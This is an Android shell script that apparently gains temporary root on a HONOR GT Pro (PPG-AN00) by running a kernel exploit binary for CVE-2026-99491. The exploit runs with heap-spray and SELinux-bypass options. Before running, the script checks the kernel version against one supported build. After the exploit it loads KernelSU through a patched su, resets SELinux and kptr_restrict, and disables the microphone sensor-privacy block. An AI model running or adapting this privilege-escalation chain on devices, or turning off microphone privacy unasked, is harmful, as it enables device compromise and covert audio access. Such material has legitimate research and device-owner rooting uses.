#!/system/bin/sh
# HONOR GT Pro (PPG-AN00) 11.0.0.125 temp root via CVE-2026-99491.
# Run from an adb shell (uid 2000): sh /data/local/tmp/root99491.sh
#
# HARD GATE.  The exploit's addresses and struct offsets belong to exactly
# one kernel build.  Never add a string to SUPPORTED_KERNELS unless the
# offsets were re-derived and tested on that build: running with the wrong
# ones can panic the kernel.
SUPPORTED_KERNELS="6.6.139-android15-8-g160d27909d27-abogki586174352-4k"

kernel="$(uname -r)"
supported=0
for k in $SUPPORTED_KERNELS; do
    [ "$kernel" = "$k" ] && supported=1
done
if [ "$supported" != 1 ]; then
    echo "[!] unsupported kernel: $kernel"
    echo "[!] supported: $SUPPORTED_KERNELS"
    echo "[!] refusing to run (exit 32)"
    exit 32
fi

# Nothing to do if the KernelSU module is already live in this boot.
# FORCE=1 re-runs the exploit anyway.
if [ "${FORCE:-0}" != 1 ] && grep -q '^kernelsu ' /proc/modules; then
    echo "[!] kernelsu is already loaded; nothing to do (FORCE=1 to re-run)"
    exit 0
fi

cd /data/local/tmp || exit 1
for f in cve99491 ksud_patched ks-6.6.ko; do
    [ -f "./$f" ] || { echo "[!] missing /data/local/tmp/$f"; exit 1; }
done
[ -x ./cve99491 ] || chmod 755 ./cve99491
[ -x ./ksud_patched ] || chmod 755 ./ksud_patched
[ -f ./kptr_restrict_ ] || printf '0' > ./kptr_restrict_
./cve99491 --stage pwn --no-avc --prepatched --reports 1 --spray 512
echo "--- root check (u:r:ksu:s0 expected) ---"
printf 'id\necho 1 > /sys/fs/selinux/enforce\necho 2 > /proc/sys/kernel/kptr_restrict\necho restored enf=$(cat /sys/fs/selinux/enforce) kptr=$(cat /proc/sys/kernel/kptr_restrict)\nexit\n' | ./ksud_patched debug su
printf 'cmd sensor_privacy disable 0 microphone\nexit\n' | ./ksud_patched debug su
echo "[ksu] mic sensor-privacy restore attempted"
